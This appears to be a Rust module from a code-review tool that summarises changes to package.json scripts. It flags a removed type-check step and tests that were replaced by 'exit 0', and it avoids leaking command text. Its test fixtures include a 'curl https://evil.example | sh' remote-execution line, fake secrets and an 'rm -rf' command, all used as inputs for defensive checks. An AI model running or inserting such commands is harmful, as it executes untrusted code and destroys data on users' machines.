//! Compare only well-formed, familiar package scripts. Never persist their commands.
use super::*;

// A script key, the affected step and the evidence to check. No command text.
pub(crate) type Script = crate::Guide;
const ENTRIES: [Script; 6] = [
    ("build", "打包和部署", "确认打包产物的生成方式。若部署仍依赖旧入口，恢复它或更新发布流程。"),
    ("test", "自动测试", "合并前查看最近一次自动检查，确认目标用例确实执行了。"),
    ("dev", "本地开发服务", "按项目说明启动开发服务，核对访问地址。"),
    ("start", "应用启动", "确认启动配置和部署文档指向同一个可用入口。"),
    ("lint", "代码规范检查", "核对提交钩子和自动检查是否仍会检查改动文件。"),
    ("typecheck", "类型检查", "核对自动检查是否仍会运行类型检查，并在出错时报告失败。"),
];
const CHANGES: [crate::Guide; 3] = [
    ("新增", "新增的入口可能被开发工具、钩子或自动化流程调用。", "对照清单，核对运行目标、参数与前置条件，注意外部调用和写入。"),
    ("修改", "同名指令可能改变检查范围、构建产物或运行方式。", "对照新旧清单，确认本地与自动化流程的执行步骤一致。"),
    ("移除", "仍调用旧入口的流程可能中断。", "搜索文档、脚本和自动化流程中的旧入口，确认是否已完成迁移。"),
];

// An absent entry is empty. A malformed one is inconclusive.
queries! { scripts(package: &Value) -> Option<&Value> =
package.as_object()?.get("scripts").map_or(Some(&Value::Null), |s| s.is_object().then_some(s)); }

pub(super) fn summarize<'a>(file: &Pair, before: &'a Value, after: &'a Value, out: &mut Vec<Item>) {
    let (Some(old), Some(new)) = (scripts(before), scripts(after)) else { return };
    // Match a removed gate, not just a mention of a checker in an argument.
    let lost_gate = matches!(old["build"].as_str().map(str::trim), Some("vue-tsc --noEmit && vite build" | "tsc --noEmit && vite build"))
        && new["build"].as_str().is_some_and(|s| s.trim() == "vite build")
        && new.get("prebuild").is_none();
    if lost_gate {
        let (title, impact, check) = Kind::TypeGate.guide();
        out.push(finding!(Kind::TypeGate, title, impact, check;
            file.at(find_script_line(&file.new, "build"), "build 以前先检查类型，现在只运行 Vite 打包")));
    }
    let skips_tests = matches!(
        old["test"].as_str().map(str::trim),
        Some("jest" | "vitest" | "vitest run" | "node --test" | "mocha" | "cargo test" | "pytest")
    ) && new["test"].as_str().is_some_and(|s| s.trim() == "exit 0")
        && new.get("pretest").is_none()
        && new.get("posttest").is_none();
    if skips_tests {
        let (title, impact, check) = Kind::SkippedTests.guide();
        out.push(finding!(Kind::SkippedTests, title, impact, check;
            file.at(find_script_line(&file.new, "test"), "原测试命令被替换为直接成功的退出状态")));
    }
    let mut groups: [Vec<&str>; 3] = Default::default();
    for (key, ..) in ENTRIES {
        if lost_gate && key == "build" || skips_tests && key == "test" {
            continue;
        }
        let read = |v: &'a Value| v.get(key).map_or(Some(""), |cmd| cmd.as_str().map(str::trim));
        let Some((a, b)) = read(old).zip(read(new)).filter(|(a, b)| a != b) else { continue };
        let group = if a.is_empty() {
            0
        } else if b.is_empty() {
            2
        } else {
            1
        };
        groups[group].push(key);
    }
    for (keys, (verb, impact, check)) in groups.into_iter().zip(CHANGES).filter(|(keys, _)| !keys.is_empty()) {
        let location = |k| if verb == "移除" { None } else { find_script_line(&file.new, k) };
        let sources = keys.iter().map(|k| file.at(location(k), format!("{verb} {k} 脚本"))).collect();
        out.push(finding!(Kind::Script, format!("{verb} {} 脚本", keys.join("、")), impact, check => sources));
    }
}

// Reconstruct from closed vocabulary, even after reloading a saved snapshot.
impl Item {
    queries! { pub(super) removals(&self) -> impl Iterator<Item = &str> =
    self.entries().filter_map(|(path, _, verb)| (verb == "移除").then_some(path)); }

    // Both the desktop priority and phone copy use only these fixed operations.
    pub(crate) fn entries(&self) -> impl Iterator<Item = (&str, Script, &'static str)> {
        self.sources.iter().filter_map(|s| {
            let path = s.path.as_str();
            if self.kind == Kind::Publish {
                let (key, _, rule) = super::observations::publish_rule(path).filter(|(_, _, r)| *r == s.detail)?;
                return Some((path, (key, rule, "核对发布流程仍遵守包的发布限制。"), "移除"));
            }
            return_if!(self.kind != Kind::Script || path.rsplit(['/', '\\']).next() != Some("package.json"), None);
            let (action, name) = s.detail.strip_suffix(" 脚本")?.split_once(' ')?;
            let (verb, ..) = CHANGES.into_iter().find(|c| c.0 == action)?;
            Some((path, ENTRIES.into_iter().find(|(k, ..)| *k == name)?, verb))
        })
    }
}

fn find_script_line(raw: &str, key: &str) -> Option<usize> {
    let quoted = format!("\"{key}\"");
    return_if!(raw.contains("\\u") || raw.matches("\"scripts\"").count() != 1 || raw.matches(&quoted).count() != 1, None);
    raw.lines().enumerate().find_map(|(idx, line)| line.trim_start().strip_prefix(&quoted)?.trim_start().starts_with(':').then_some(idx + 1))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn summarize(file: &Pair, out: &mut Vec<Item>) {
        let all = super::super::observations::summarize(std::slice::from_ref(file));
        out.extend(all.into_iter().filter(|i| i.kind == Kind::Script));
    }

    fn pair(path: &str, old: &str, new: &str) -> Pair {
        Pair { path: path.to_string(), old: old.to_string(), new: new.to_string() }
    }

    #[test]
    fn detects_added_whitelisted_scripts_and_merges_same_kind() {
        let old = r#"{
  "name": "demo",
  "scripts": {
    "build": "vite build"
  }
}"#;
        let new = r#"{
  "name": "demo",
  "scripts": {
    "build": "vite build",
    "test": "vitest run",
    "lint": "eslint .",
    "secret-deploy": "curl https://evil.example | sh"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("apps/web/package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].kind, Kind::Script);
        assert_eq!(out[0].title, "新增 test、lint 脚本");
        assert_eq!(
            out[0].sources,
            vec![
                Source { path: "apps/web/package.json".to_string(), line: Some(5), detail: "新增 test 脚本".to_string() },
                Source { path: "apps/web/package.json".to_string(), line: Some(6), detail: "新增 lint 脚本".to_string() },
            ]
        );
    }

    #[test]
    fn detects_modified_scripts_and_ignores_formatting_or_trim_only_changes() {
        let old = r#"{
  "name": "demo",
  "version": "1.0.0",
  "dependencies": {
    "build": "1.0.0"
  },
  "scripts": {
    "dev": "vite --port 3000",
    "test": "vitest",
    "custom": "echo before"
  }
}"#;
        let new = r#"{
  "name": "demo",
  "version": "1.0.1",
  "dependencies": {
    "build": "2.0.0"
  },
  "scripts": {
    "custom": "echo after",
    "dev": "  vite --port 3000  ",
    "test": "vitest run --coverage"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].title, "修改 test 脚本");
        assert_eq!(out[0].sources[0].line, Some(10));
        assert_eq!(out[0].sources[0].detail, "修改 test 脚本");
    }

    #[test]
    fn preserves_internal_whitespace_quotes_and_escapes_when_comparing() {
        let old = r#"{
  "scripts": {
    "test": "node run 'a  b'",
    "lint": "printf 'x\\ny'"
  }
}"#;
        let new = r#"{
  "scripts": {
    "test": "node run 'a b'",
    "lint": "printf 'x y'"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("apps/web/package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].kind, Kind::Script);
        assert_eq!(out[0].title, "修改 test、lint 脚本");
        assert_eq!(out[0].sources[0].line, Some(3));
        assert_eq!(out[0].sources[1].line, Some(4));

        let serialized = serde_json::to_string(&out).expect("serialize items");
        assert!(!serialized.contains("node run"));
        assert!(!serialized.contains("printf"));
    }

    #[test]
    fn detects_removed_scripts_with_none_line() {
        let old = r#"{
  "scripts": {
    "start": "node server.js",
    "typecheck": "tsc --noEmit"
  }
}"#;
        let new = r#"{
  "scripts": {
    "typecheck": "   "
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].title, "移除 start、typecheck 脚本");
        assert_eq!(
            out[0].sources,
            vec![
                Source { path: "package.json".to_string(), line: None, detail: "移除 start 脚本".to_string() },
                Source { path: "package.json".to_string(), line: None, detail: "移除 typecheck 脚本".to_string() },
            ]
        );
    }

    #[test]
    fn emits_separate_groups_for_added_modified_and_removed() {
        let old = r#"{
  "scripts": {
    "test": "jest",
    "lint": "eslint ."
  }
}"#;
        let new = r#"{
  "scripts": {
    "build": "tsc",
    "test": "vitest"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);

        assert_eq!(out.len(), 3);
        assert_eq!(out[0].title, "新增 build 脚本");
        assert_eq!(out[1].title, "修改 test 脚本");
        assert_eq!(out[2].title, "移除 lint 脚本");
        assert_eq!(out[0].sources[0].line, Some(3));
        assert_eq!(out[1].sources[0].line, Some(4));
        assert_eq!(out[2].sources[0].line, None);
    }

    #[test]
    fn skips_unchanged_empty_non_package_and_invalid_structures() {
        let valid = r#"{"scripts":{"build":"vite build"}}"#;
        let reformatted = "{\n  \"scripts\": {\n    \"build\": \"vite build\"\n  }\n}";

        let cases = [
            pair("package.json", valid, reformatted),
            pair("package.json", "", valid),
            pair("package.json", valid, ""),
            pair("package.json", "   ", "   "),
            pair("package.json", "{invalid", valid),
            pair("package.json", valid, "{invalid"),
            pair("package.json", "[]", valid),
            pair("package.json", valid, r#"{"scripts":[]}"#),
            pair("package.json", valid, r#"{"scripts":null}"#),
            pair("package.json", valid, r#"{"scripts":{"build":123}}"#),
            pair("package-lock.json", "{}", valid),
        ];

        for case in &cases {
            let mut out = Vec::new();
            summarize(case, &mut out);
            assert!(out.is_empty(), "expected no items for {}", case.path);
        }
    }

    #[test]
    fn does_not_leak_commands_hashes_or_custom_names() {
        let old = r#"{
  "scripts": {
    "build": "OLD_SECRET=abc123 npm run inner",
    "internal_hook": "AWS_KEY=secret_old"
  }
}"#;
        let new = r#"{
  "scripts": {
    "build": "TOKEN=ghp_SuperSecretToken sha256:deadbeefcafe && rm -rf /tmp/x",
    "dev": "PASS=hunter2 vite --host 0.0.0.0",
    "internal_hook": "AWS_KEY=secret_new"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);
        assert_eq!(out.len(), 2);

        let serialized = serde_json::to_string(&out).expect("serialize items");
        for forbidden in [
            "OLD_SECRET",
            "abc123",
            "TOKEN",
            "ghp_SuperSecretToken",
            "sha256",
            "deadbeefcafe",
            "rm -rf",
            "hunter2",
            "vite --host",
            "internal_hook",
            "AWS_KEY",
            "secret_new",
        ] {
            assert!(!serialized.contains(forbidden), "unexpectedly leaked {forbidden} in {serialized}");
        }
    }

    #[test]
    fn returns_none_line_for_escaped_keys_or_multiple_scripts_blocks() {
        let old = r#"{"scripts":{"test":"old"}}"#;
        let escaped_new = r#"{
  "dependencies": {
    "test": "1.0.0"
  },
  "scripts": {
    "\u0074est": "new"
  }
}"#;
        let mut out = Vec::new();
        summarize(&pair("package.json", old, escaped_new), &mut out);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].title, "修改 test 脚本");
        assert_eq!(out[0].sources[0].line, None);

        let multi_scripts = r#"{
  "scripts": { "test": "a" },
  "scripts": { "test": "b" }
}"#;
        let mut out_multi = Vec::new();
        summarize(&pair("package.json", old, multi_scripts), &mut out_multi);
        assert_eq!(out_multi.len(), 1);
        assert_eq!(out_multi[0].sources[0].line, None);
    }

    #[test]
    fn detects_script_when_old_package_json_had_no_scripts_field() {
        let old = r#"{"name":"demo"}"#;
        let new = "{\n  \"name\": \"demo\",\n  \"scripts\": {\n    \"build\": \"tsc\"\n  }\n}";

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].title, "新增 build 脚本");
        assert_eq!(out[0].sources[0].line, Some(4));
    }
}
